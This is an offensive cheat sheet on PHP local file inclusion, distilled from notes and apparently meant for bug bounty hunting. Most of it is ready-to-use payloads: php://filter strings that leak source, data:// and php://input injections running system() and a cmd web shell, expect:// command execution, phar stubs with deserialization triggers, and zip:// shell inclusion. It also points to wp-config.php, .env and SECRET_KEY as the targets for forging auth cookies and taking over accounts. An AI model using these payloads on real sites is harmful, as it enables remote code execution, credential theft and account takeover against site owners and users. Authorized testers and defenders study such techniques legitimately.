# LFI: include sinks and PHP wrappers

Distilled from notes 02, 03, 04, 06. Paraphrased. LFI = the path reaches an include/require sink, so the file EXECUTES.

## LFI vs RFI vs traversal
- **Traversal** = read a file via a controlled path.
- **LFI** = that path reaches `include()/require()/include_once/require_once` -> the included file is EXECUTED as PHP. Possible wherever an include sink takes user input. RCE via wrappers/poisoning.
- **RFI** = include a REMOTE URL (attacker-hosted) -> instant RCE, but needs `allow_url_include=On` (rare today).

## Confirm LFI (vs plain read)
Include a known PHP file and see if it EXECUTES (renders) rather than printing source. Then read source without executing via `php://filter` (below). CRITICAL (eval/cross-skill): a file served from a non-exec location returns as RAW SOURCE - your payload string echoes but didn't run. Confirm execution with a COMPUTED marker (output of `1+1` = `2`), not the literal payload reflected.

## PHP wrappers (the LFI toolkit)
- **`php://filter`** - read source WITHOUT executing (defeats "it only includes"):
  `php://filter/convert.base64-encode/resource=index.php` -> base64 of the source. Add `zlib.deflate` for large/limited output (`php://filter/zlib.deflate/convert.base64-encode/resource=...`, decode base64 then `zlib.decompress(d,-15)`). FIRST move on any LFI: leak the app source to find secrets, DB config, more sinks. Wrapper names are case-insensitive (`PhP://`).
- **`data://`** - inline code (needs `allow_url_include=On`): `data://text/plain;base64,<b64 of <?php system($_GET['cmd']);?>>` or `data://text/plain,<?php system('id');?>`.
- **`expect://`** - direct command exec (needs the expect extension): `expect://id`.
- **`php://input`** - the POST body is treated as the included code: `?page=php://input` + body `<?php system('id'); ?>`.
- **`phar://`** - two uses: (1) a crafted `.phar` whose stub is `<?php __HALT_COMPILER(); system("ls"); ?>` executes on include; (2) PHAR-METADATA DESERIALIZATION fires on ANY file op (`file_exists/fopen/file_get_contents/unlink/getimagesize/md5_file/filesize`) against a `phar://` path - even a READ-ONLY LFI deserializes it, so if the app has a class with a dangerous `__destruct`/`__wakeup`, RCE. PHP 8 keeps phar enabled. Upload the phar disguised as an image, trigger via `phar://.../avatar.jpg/x`. (cross-ref insecure-deserialization; bounty EUR5k-15k.)
- **`zip://`** - include a PHP shell inside an uploaded zip: `zip://path/to/upload.zip%23rce.php` (`%23` = `#`). (cross-ref file-upload.)

## Where include sinks hide (source review, Wordfence)
`include($_GET['page'])`, `require(BASE . $_REQUEST['tpl'])`, template/view loaders, language/skin selectors, AJAX `action` handlers that load a partial by name, download/export endpoints. In CMS plugins/themes, grep for include/require/file_get_contents/readfile/fopen with a request-derived path component.

## The highest-value read on any app
`php://filter/convert.base64-encode/resource=` the app's CONFIG: `wp-config.php` (DB creds + AUTH keys/salts -> forge auth cookies), `.env`, `config.php`, `settings.py` (Django `SECRET_KEY`), `application.properties`, `secrets.yml`/`secret_key_base`. That secret is the pivot from LFI/read to ATO or RCE (see lfi-to-rce + note 11 GitLab).
